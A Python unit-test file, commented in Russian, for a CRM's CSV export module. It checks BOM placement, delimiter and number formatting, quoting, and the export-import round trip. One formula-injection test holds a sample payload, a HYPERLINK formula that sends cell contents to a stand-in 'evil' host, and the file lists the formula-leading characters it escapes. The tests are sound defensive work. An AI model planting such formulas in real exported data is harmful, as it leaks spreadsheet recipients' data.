"""DATA-05, строка выгрузки: единственный дом форматирования CSV.

Файл держит первую задачу плана ``10-12``: модуль
:mod:`corecrm.app.exports` — BOM, разделитель, экранирование формул,
закрытый список поверхностей и круг «выгрузил → залил».

**Почему узлы здесь, а не на живой базе.** Форма строки CSV — арифметика над
списком кортежей, и платить контейнером за сложение кавычек значило бы ровно
то, от чего отказались ``app/custom_fields.py`` и ``tests/unit/
test_stage_rules.py``. Рубеж изоляции — другое утверждение, и оно проверяется
на настоящем PostgreSQL (``tests/integration/test_export_rls.py``).

Что именно ловится, по одному симптому на узел:

* **BOM приклеен к телу, а не отдан первым куском.** Конкатенация собирает
  тело в памяти — то есть отменяет весь смысл потока. Узел смотрит на БАЙТЫ:
  на строке BOM — один невидимый знак, на байтах — три.
* **BOM отдан дважды.** Второй BOM в середине файла — невидимая глазом пара
  знаков в первой ячейке строки, и ни один разборщик о ней не скажет.
* **Имя клиента доехало исполняемой формулой.** Имя пишет ОТПРАВИТЕЛЬ письма,
  а исполняет Excel ПОЛУЧАТЕЛЯ файла.
* **Экранирование съело отрицательную сумму.** Правило «всё, что начинается с
  минуса», применённое к числам, испортит каждую отрицательную сумму, и в
  Excel это выглядит как текст — то есть исправно.
* **Своё экранирование кавычек.** Кавычка внутри значения, перевод строки
  внутри значения и разделитель внутри значения — три случая, и каждый молчит.
* **Шестая поверхность выгрузки завелась молча.** Список закрыт (§ Экран 40),
  и его размер утверждается ЧИСЛОМ.
* **Круг «выгрузил → поправил → залил» разомкнулся.** Байты собственной
  выгрузки, поданные собственному импорту, обязаны дать те же строки.
"""

from __future__ import annotations

import ast
import uuid
from datetime import UTC, datetime
from decimal import Decimal
from pathlib import Path
from typing import Final

import pytest

from corecrm.app.exports import (
    BOM,
    CHUNK_CHARS,
    DELIMITER,
    EXPORTABLE_SURFACES,
    FORMULA_LEADERS,
    escape_cell,
    export_filename,
    format_cell,
    rows_to_csv,
)
from corecrm.app.imports.parse import csv_records, decode_csv, table

#: ``parents[2]`` — ``backend/``: файл лежит в ``backend/tests/unit``.
BACKEND_ROOT: Final[Path] = Path(__file__).resolve().parents[2]

EXPORTS_SOURCE: Final[Path] = BACKEND_ROOT / "src" / "corecrm" / "app" / "exports.py"

#: Чего в чистом модуле быть не может. Имена ПОЛНЫЕ и сверяются префиксом —
#: форма ``tests/unit/test_stage_rules.py`` дословно (канарейка чистоты
#: ``10-03``): ``from corecrm.adapters.db.uow import …`` обязан ловиться так
#: же, как ``import psycopg``, иначе запрет держится только на верхнем уровне
#: пакета.
FORBIDDEN_IMPORTS: Final[frozenset[str]] = frozenset(
    {"psycopg", "fastapi", "starlette", "corecrm.adapters", "corecrm.api"}
)

#: Заголовок выгрузки доски — тот же, что у ручки (``queries/deals.py``).
#: Здесь он написан руками намеренно: узел круга обязан сверять СТРОКИ, а не
#: сверяться сам с собой через ту же константу.
HEADER: Final[tuple[str, ...]] = (
    "Сделка",
    "Клиент",
    "Стадия",
    "Сумма",
    "Валюта",
    "Дней на стадии",
    "Дата перехода",
)


def body_of(header: tuple[str, ...], rows: list[tuple[object, ...]]) -> str:
    """Готовый файл одной строкой. Предмет узлов формы — текст, не куски."""
    return "".join(rows_to_csv(header, rows))


def raw_of(header: tuple[str, ...], rows: list[tuple[object, ...]]) -> bytes:
    """Готовый файл БАЙТАМИ — ровно то, что уедет в браузер."""
    return body_of(header, rows).encode("utf-8")


# ---------------------------------------------------------------------------
# Чистота модуля и закрытый список поверхностей
# ---------------------------------------------------------------------------


def imported_modules(source: str) -> set[str]:
    found: set[str] = set()
    for node in ast.walk(ast.parse(source)):
        if isinstance(node, ast.Import):
            found.update(alias.name for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            found.add(node.module)
    return found


def test_the_export_module_is_pure() -> None:
    """Ни ``psycopg``, ни ``fastapi``, ни адаптеров, ни поверхностей.

    Утверждается РАЗБОРОМ ИСХОДНИКА, а не доверием к докстроке (канарейка
    чистоты ``10-03``). Модуль форматирования, дотянувшийся до драйвера,
    перестаёт быть прогоняемым списком кортежей — и первым это обнаружит
    прогон быстрой полосы, где базы нет вовсе.
    """
    found = {
        name
        for name in imported_modules(EXPORTS_SOURCE.read_text(encoding="utf-8"))
        for forbidden in FORBIDDEN_IMPORTS
        if name == forbidden or name.startswith(f"{forbidden}.")
    }
    assert found == set(), (
        f"чистый модуль выгрузки пошёл в инфраструктуру: {sorted(found)}. "
        f"Запросы живут в app/queries/, поток — в api/"
    )


def test_the_list_of_exportable_surfaces_is_closed_and_its_size_is_a_number() -> None:
    """ПЯТЬ поверхностей (``10-UI-SPEC § Экран 40``), и число утверждается.

    Шестая поверхность, заведённая молча, ОБХОДИТ правило охвата (P10-26), а
    не расширяет его: «любой список» непроверяемо, поэтому список закрыт, и
    закрыт он числом, а не намерением.
    """
    assert len(EXPORTABLE_SURFACES) == 5, sorted(EXPORTABLE_SURFACES)
    assert EXPORTABLE_SURFACES == frozenset(
        {"clients", "deals", "reports.funnel", "reports.activity", "reports.load"}
    )
    assert isinstance(EXPORTABLE_SURFACES, frozenset), "список обязан быть неизменяемым"


def test_the_delimiter_decision_is_written_with_its_assumption() -> None:
    """``;`` объявлен с доводом И с пометкой ``[ASSUMED]`` A3.

    Excel на машине нет, открытие НЕ проверено, и закрывается это ручным
    пунктом приёмки плана ``10-27``, а не узлом. Абзац, потерявший оговорку,
    превращает предположение в измеренный факт.
    """
    source = EXPORTS_SOURCE.read_text(encoding="utf-8")
    assert DELIMITER == ";"
    assert "[ASSUMED]" in source and "A3" in source, "пометка предположения потеряна"
    assert "10-27" in source, "адрес ручного пункта приёмки не назван"
    assert "разделител" in source.lower(), "довод про системный разделитель списка не записан"


# ---------------------------------------------------------------------------
# BOM: один раз, первым куском, на БАЙТАХ
# ---------------------------------------------------------------------------


def test_the_bom_is_the_very_first_chunk_and_it_is_three_bytes() -> None:
    """BOM отдаётся ПЕРВЫМ КУСКОМ генератора, а не конкатенацией к телу.

    Конкатенация собирает тело в памяти — то есть отменяет весь смысл потока
    и делает замер ``10-RESEARCH § 3.3`` неприменимым.
    """
    chunks = list(rows_to_csv(HEADER, [("Сделка", "Клиент", "Стадия", None, None, 0, None)]))
    assert chunks[0] == BOM, "первый кусок генератора — не BOM"
    assert BOM.encode("utf-8") == b"\xef\xbb\xbf"
    assert raw_of(HEADER, []).startswith(b"\xef\xbb\xbf")


def test_the_bom_appears_exactly_once_and_only_at_the_head() -> None:
    """Второй BOM в середине файла — невидимая глазом пара знаков в ячейке.

    Узел считает вхождения в БАЙТАХ: на строке BOM — один знак, и «ровно
    один» там утверждается о другом предмете.
    """
    rows: list[tuple[object, ...]] = [
        (f"Сделка {number}", "ООО «Ветропарк»", "Переговоры", None, None, number, None)
        for number in range(400)
    ]
    raw = raw_of(HEADER, rows)
    assert raw.count(b"\xef\xbb\xbf") == 1, "BOM встретился не один раз"
    assert raw.index(b"\xef\xbb\xbf") == 0, "BOM стоит не в голове тела"


def test_the_chunks_are_not_one_row_each() -> None:
    """Кусок — не меньше 64 КиБ: поток по строке — это поток из пакетов TCP.

    Хвост короче куска законен и обязателен: иначе последние строки файла не
    уехали бы вовсе.
    """
    assert CHUNK_CHARS == 64 * 1024
    rows: list[tuple[object, ...]] = [
        (f"Сделка {number}", "ООО «Ветропарк»", "Переговоры", None, None, number, None)
        for number in range(4000)
    ]
    chunks = list(rows_to_csv(HEADER, rows))
    assert len(chunks) >= 3, "на четырёх тысячах строк кусок должен был смениться"
    assert chunks[0] == BOM
    for chunk in chunks[1:-1]:
        assert len(chunk) >= CHUNK_CHARS, "кусок короче объявленного размера"
    assert len(chunks) < len(rows), "генератор отдаёт по строке — это не кусок"


# ---------------------------------------------------------------------------
# Формульная инъекция: шесть узлов, два из них — про отрицательные числа
# ---------------------------------------------------------------------------


def test_a_formula_from_a_client_name_does_not_arrive_executable() -> None:
    """``=HYPERLINK(…)`` в имени клиента экранируется ведущим апострофом.

    Имя клиента пишет отправитель письма, а не мы (граница доверия
    ``10-RESEARCH § 3.6``); выгрузка превращает нашу запись в исполняемое у
    получателя.
    """
    evil = '=HYPERLINK("http://зло/"&A1;"нажми")'
    assert escape_cell(evil) == f"'{evil}"
    assert format_cell(evil) == f"'{evil}"
    # Значение несёт и ``;``, и кавычки, поэтому ``csv.writer`` берёт его в
    # кавычки — апостроф встаёт ВНУТРИ них, первым знаком САМОГО значения.
    # Ожидание узла исправлено ДО зелени, а не подогнано после: кавычки здесь —
    # работа ``csv.writer``, и узел, написанный на голом ``'=HYPERLINK``,
    # проверял бы отсутствие кавычек, а не экранирование формулы.
    body = body_of(("Клиент",), [(evil,)])
    assert "\n\"'=HYPERLINK" in body.replace("\r\n", "\n"), body


@pytest.mark.parametrize("leader", ["=", "+", "-", "@", "\t", "\r"])
def test_every_declared_leader_is_escaped(leader: str) -> None:
    """Шесть ведущих знаков — закрытый список, и он утверждается поимённо."""
    assert FORMULA_LEADERS == ("=", "+", "-", "@", "\t", "\r")
    assert escape_cell(f"{leader}зло") == f"'{leader}зло"


def test_a_phone_number_starting_with_plus_is_escaped() -> None:
    """``+7 (999) 000-00-00`` — ТЕКСТ, начинающийся с ``+``, и он экранируется.

    Это не перестраховка: Excel вычисляет ``+7 (999)…`` как выражение.
    """
    assert escape_cell("+7 (999) 000-00-00") == "'+7 (999) 000-00-00"


def test_a_negative_amount_is_not_escaped() -> None:
    """ЧИСЛО ``-450000,50`` формулой не является и апострофа не получает.

    Первая половина решения по минусу: правило применяется к ТЕКСТОВЫМ
    ячейкам, числовые форматируются отдельно. Экранированная сумма в Excel
    выглядит как текст — то есть исправно.
    """
    assert format_cell(Decimal("-450000.50")) == "-450000,50"
    assert format_cell(-450000) == "-450000"
    assert not format_cell(Decimal("-450000.50")).startswith("'")


def test_a_negative_looking_text_is_escaped() -> None:
    """Вторая половина того же решения: ТЕКСТ ``-A1`` апостроф получает.

    Две половины обязательны обе: узел только на числе зелен у реализации,
    которая не экранирует минус вовсе; узел только на тексте зелен у той,
    которая экранирует каждую отрицательную сумму.
    """
    assert format_cell("-A1") == "'-A1"
    assert format_cell("-A1*B2") == "'-A1*B2"


def test_an_ordinary_name_is_left_alone() -> None:
    """Апостроф не приклеивается к тому, что формулой не выглядит.

    Иначе гейт «чинится» экранированием всего подряд, и каждое имя клиента в
    файле начинается с апострофа.
    """
    assert escape_cell("ООО «Ветропарк»") == "ООО «Ветропарк»"
    assert format_cell(None) == ""
    assert format_cell("") == ""


# ---------------------------------------------------------------------------
# Кавычки, разделитель и перевод строки — работа csv.writer, а не наша
# ---------------------------------------------------------------------------


def test_a_value_carrying_the_delimiter_is_quoted() -> None:
    """``ООО «Ветер; и парус»`` не обязан разъезжаться на две колонки."""
    body = body_of(("Клиент",), [("ООО «Ветер; и парус»",)])
    assert '"ООО «Ветер; и парус»"' in body, body


def test_a_value_carrying_a_newline_is_quoted() -> None:
    """Перевод строки внутри значения не обязан разрывать запись."""
    body = body_of(("Сделка",), [("Первая строка\nвторая строка",)])
    assert '"Первая строка\nвторая строка"' in body, body


def test_a_value_carrying_a_quote_is_doubled() -> None:
    """Кавычка внутри значения удваивается — правило RFC 4180, а не наше."""
    body = body_of(("Сделка",), [('Поставка "под ключ"',)])
    assert '"Поставка ""под ключ"""' in body, body


def test_the_module_does_not_hand_roll_quoting() -> None:
    """Своего экранирования кавычек в исходнике нет — только ``csv.writer``.

    Три случая (кавычка, перевод строки, разделитель внутри значения), и
    каждый молчит. Рукописный вариант закрывает один и роняет два.
    """
    source = EXPORTS_SOURCE.read_text(encoding="utf-8")
    assert "csv.writer" in source, "строку собирает не csv.writer"
    body = source.split('"""', 2)[2]
    assert "replace('\"'" not in body, "в модуле рукописное удвоение кавычек"


# ---------------------------------------------------------------------------
# Числа, даты и пустые значения
# ---------------------------------------------------------------------------


def test_numbers_use_the_comma_of_the_russian_locale() -> None:
    """Десятичная запятая — та же развилка ``[ASSUMED]`` A3, что и ``;``.

    Точка в русской локали Excel читается как текст; наш собственный импорт
    запятую принимает (``app/imports/parse.py::_amount``).
    """
    assert format_cell(Decimal("450000.50")) == "450000,50"
    assert format_cell(Decimal("450000.00")) == "450000,00"
    assert format_cell(12) == "12"


def test_dates_use_the_format_the_import_reads_back() -> None:
    """``ДД.ММ.ГГГГ`` — ровно то, что разбирает ``parse.py::_date``."""
    assert format_cell(datetime(2026, 9, 27, 14, 5, tzinfo=UTC)) == "27.09.2026"


def test_an_identifier_survives_as_text() -> None:
    """UUID печатается своей строкой и апострофа не получает."""
    identifier = uuid.UUID("00000000-0000-0000-0000-0000000000a1")
    assert format_cell(identifier) == str(identifier)


def test_the_filename_carries_the_month_and_the_extension() -> None:
    """Имя файла русское — процентное кодирование заголовка обязано быть."""
    assert export_filename("Воронка", datetime(2026, 9, 27, tzinfo=UTC).date()) == (
        "Воронка 2026-09.csv"
    )


# ---------------------------------------------------------------------------
# Круг «выгрузил → поправил → залил»
# ---------------------------------------------------------------------------


def test_the_bytes_of_the_export_come_back_through_our_own_import() -> None:
    """Байты выгрузки, поданные ``app/imports/parse.py``, дают ТЕ ЖЕ строки.

    Предмет — БАЙТЫ, а не строка: именно на них BOM оказывается тремя
    знаками, и именно они уедут в браузер и вернутся загрузкой. Импорт
    декодирует ``utf-8-sig`` (``10-08``), и первый заголовок приезжает без
    склеенного BOM.
    """
    rows: list[tuple[object, ...]] = [
        ("Поставка «под ключ»", "ООО «Ветропарк»", "Переговоры", "450000,50", "RUB", "12", ""),
        ("Ремонт; смета", "ЗАО «Сила»", "Договор", "", "", "0", ""),
    ]
    raw = raw_of(HEADER, rows)

    restored = table(csv_records(decode_csv(raw)))
    assert restored.header == HEADER, restored.header
    assert [row.values for row in restored.rows] == [tuple(row) for row in rows]


def test_the_round_trip_is_red_when_the_bom_is_decoded_naively() -> None:
    """ПРОБА СРЫВОМ круга: ``utf-8`` вместо ``utf-8-sig`` красит ПЕРВЫЙ заголовок.

    Разбор, декодирующий наивным ``utf-8``, получит первую колонку с именем
    ``﻿Сделка``, не сопоставит её с ожидаемым заголовком и объявит
    обязательное поле отсутствующим — на файле, который сам же и выдал. Отказ
    будет выглядеть исправно, и это ровно то, что узел выше обязан ловить.
    """
    raw = raw_of(HEADER, [("Сделка", "Клиент", "Стадия", "", "", "0", "")])

    naive = table(csv_records(raw.decode("utf-8")))
    assert naive.header[0] == "﻿Сделка", naive.header[0]
    assert naive.header != HEADER, "проба срывом не покрасила заголовок"
